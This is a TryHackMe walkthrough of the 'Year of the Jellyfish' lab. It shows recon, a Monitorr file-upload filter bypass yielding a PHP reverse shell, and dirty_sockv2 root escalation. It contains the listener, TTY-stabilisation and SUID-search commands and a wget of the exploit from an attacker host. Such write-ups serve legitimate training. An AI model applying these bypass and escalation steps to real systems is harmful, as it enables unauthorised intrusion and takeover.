
# TryHackMe: Year of the Jellyfish - Walkthrough

![Room Banner](./PoC/31effaad1c9a1bccf77986649df555f0.png)

## 📋 Room Information

* **Platform:** TryHackMe
* **Room Name:** Year of the Jellyfish
* **Difficulty:** Hard
* **Category / Domain:** Web Exploitation / Privilege Escalation (Linux)
* **Author:** MD.SYFUL HAQUE
* **Tools Used:** `nmap`, `curl` / `python3`, `nc` (Netcat), `dirty_sockv2`

---

## 📝 Executive Summary

This report documents the penetration testing walkthrough for the **Year of the Jellyfish** machine on TryHackMe. The objective of the assessment was to identify exposed attack surfaces, exploit web application vulnerabilities to gain initial access, and escalate privileges to full `root` control.

During reconnaissance, SSL certificate enumeration revealed an internal monitoring subdomain (`monitorr.robyns-petshop.thm`) running **Monitorr 1.7.6m**. By bypassing client-side verification checks and file upload extension filters, an unauthenticated Remote Code Execution (RCE) vulnerability (**CVE-2020-28871**) was exploited to obtain a low-privileged reverse shell as `www-data`. Subsequent post-exploitation enumeration identified an outdated `snapd` daemon (`2.32.5+18.04`), which was leveraged via the **dirty_sockv2** local privilege escalation exploit (**CVE-2019-7304**) to achieve full `root` access and compromise the target system.



## 🎯 Scenario

As an external penetration tester, you have been tasked with conducting a black-box security assessment against the **Year of the Jellyfish** web infrastructure (`robyns-petshop.thm`). The primary objective is to enumerate exposed services, identify hidden web applications or administrative interfaces, and exploit any discovered vulnerabilities to establish a foothold on the underlying Linux server. Once initial access is achieved, the scope extends to performing local enumeration and privilege escalation to demonstrate full system compromise by retrieving both the `user.txt` and `root.txt` flags.

---

## 📋 Assessment Overview

The engagement followed a structured penetration testing methodology broken down into four key phases:

* **Reconnaissance & Enumeration:** Conducted active network port scanning (`nmap`) and SSL/TLS certificate inspection to map the external attack surface, uncovering the hidden `monitorr.robyns-petshop.thm` subdomain.
* **Vulnerability Analysis:** Fingerprinted the exposed **Monitorr 1.7.6m** web application and identified an unauthenticated arbitrary file upload vulnerability (**CVE-2020-28871**) stemming from weak client-side validation and extension filtering.
* **Initial Exploitation:** Crafted a malicious PHP payload disguised as an image file to bypass upload restrictions, triggering Remote Code Execution (RCE) to gain an initial shell as `www-data`.
* **Post-Exploitation & Privilege Escalation:** Enumerated installed packages and system services, identifying a vulnerable version of `snapd` (`2.32.5+18.04`). Exploited **CVE-2019-7304** (`dirty_sockv2`) to create a local administrative user and elevate privileges to `root`.

## 🛠️ Tools Used

The following utilities and exploits were utilized across the reconnaissance, exploitation, and privilege escalation phases:

| Tool / Exploit | Category | Purpose in Engagement |
| :--- | :--- | :--- |
| **`nmap`** | Network Reconnaissance | Service discovery, port scanning, and SSL/TLS certificate enumeration. |
| **`curl` / Web Browser** | Web Enumeration & Exploitation | Inspecting HTTP headers, verifying virtual hosts, and interacting with the Monitorr application. |
| **`python3`** | Scripting & Automation | Hosting a local HTTP server (`http.server`) to transfer payloads and running exploit scripts. |
| **`nc` (Netcat)** | Post-Exploitation | Catching incoming reverse shell connections from the compromised target. |
| **`dirty_sockv2`** | Privilege Escalation | Exploiting CVE-2019-7304 in `snapd` to create a local sudoer account and gain `root` access. |

---

## 💻 Lab Environment

The assessment was conducted within an isolated virtualized network environment provided by TryHackMe:

* **Attacker Machine:** Kali Linux (Connected via TryHackMe OpenVPN `tun0` interface)
* **Target Machine:** Ubuntu 18.04 LTS (`robyns-petshop.thm` / `monitorr.robyns-petshop.thm`)
* **Network Scope:** Internal VPN subnet (`10.10.x.x` — Black-box testing with local `/etc/hosts` virtual host resolution)





## 🔍 1. Reconnaissance & Enumeration

### Nmap Scan
Start by scanning the target machine for open ports and running services using `nmap`:

```bash
nmap -sC -sV -p- -T4 <TARGET-IP> -oN nmap_scan.txt
```

![Figure 1](PoC/figure1_nmap_scan.png)
*Figure 1: Nmap full port scan showing open services including HTTP/HTTPS, Jellyfin, and SSH.*

**Scan Results:**
* `21/tcp` - FTP (vsftpd 3.0.3)
* `22/tcp` - SSH (OpenSSH 5.9p1)
* `80/tcp` - HTTP (Apache httpd 2.4.29 -> redirects to HTTPS)
* `443/tcp` - HTTPS (Apache httpd 2.4.49 - Self-signed SSL Certificate)
* `8000/tcp` - HTTP-alt
* `8096/tcp` - HTTP (Jellyfin)
* `22222/tcp` - SSH (OpenSSH 7.6p1)

### SSL Certificate & Subdomain Enumeration
Inspecting the SSL certificate on port `443` reveals several subdomains under the Subject Alternate Names (SAN) field. Add them to `/etc/hosts`:

```bash
echo "<TARGET-IP> robyns-petshop.thm dev.robyns-petshop.thm beta.robyns-petshop.thm monitorr.robyns-petshop.thm" | sudo tee -a /etc/hosts
```

![Figure 2](PoC/figure2_ssl_subdomains.png)
*Figure 2: Discovering virtual hosts from the SSL certificate SAN entries and updating `/etc/hosts`.*

---

## 💥 2. Initial Access (Monitorr RCE)

Navigating to `https://monitorr.robyns-petshop.thm` reveals an instance of **Monitorr 1.7.6m**, which is vulnerable to Unauthenticated Remote Code Execution (RCE).

![Figure 3](PoC/figure3_monitorr_dashboard.png)
*Figure 3: Monitorr 1.7.6m web interface hosted on `monitorr.robyns-petshop.thm`.*

### Exploitation Steps (Filter Bypass & Reverse Shell)
1. Bypass the initial verification check by setting the `isHuman=1` cookie and ignoring SSL certificate warnings (`verify=False`).
2. Upload a PHP reverse shell to the `/assets/php/upload.php` endpoint by bypassing file upload restrictions using double extensions (e.g., `shell.php.png` or uppercase `.pHtml`) combined with GIF magic bytes (`GIF8a;`).

![Figure 4](PoC/figure4_upload_bypass.png)
*Figure 4: Uploading the malicious PHP reverse shell payload by bypassing extension and magic-byte filters.*

3. Start a Netcat listener on the attacker machine and trigger the uploaded payload to gain a reverse shell as `www-data`:

```bash
nc -lvnp 4444
```

![Figure 5](PoC/figure5_reverse_shell.png)
*Figure 5: Receiving the reverse shell connection as `www-data` on the Netcat listener.*

### Shell Stabilization & Flag 1
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

![Figure 6](PoC/figure6_flag1.png)
*Figure 6: Stabilizing the TTY shell and retrieving `Flag 1`.*

---

## 👑 3. Privilege Escalation (Root)

Enumerate SUID/SGID binaries on the target machine:

```bash
find / -user root -perm -6000 -exec ls -ldb {} \; 2>/dev/null
```

The output highlights `/usr/lib/snapd/snap-confine`. Check the installed `snap` version:

```bash
snap --version
# snap 2.32.5+18.04
# snapd 2.32.5+18.04
```

![Figure 7](PoC/figure7_suid_snap_version.png)
*Figure 7: Identifying SUID `snap-confine` and confirming vulnerable `snapd` version `2.32.5+18.04`.*

### Dirty Sock v2 Exploit
This outdated version of `snapd` is vulnerable to the **dirty_sockv2** (CVE-2019-7304) local privilege escalation vulnerability.

1. Transfer the `dirty_sockv2.py` exploit from the attacker machine to `/dev/shm` on the target:

```bash
# Attacker Machine
python3 -m http.server 8000

# Target Machine
cd /dev/shm
wget http://<ATTACKER-IP>:8000/dirty_sockv2.py
```

2. Execute the script to create a new local user named `dirty_sock` with `sudo` privileges (password: `dirty_sock`):

```bash
python3 dirty_sockv2.py
su dirty_sock
sudo su
```

![Figure 8](PoC/figure8_dirty_sock_privesc.png)
*Figure 8: Running `dirty_sockv2.py` to escalate privileges to `root`.*

3. Once elevated to `root`, read the final flag from `/root/root.txt`:

```bash
cat /root/root.txt
```

![Figure 9](PoC/figure9_root_flag.png)
*Figure 9: Reading the final `root.txt` flag.*

---


## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.


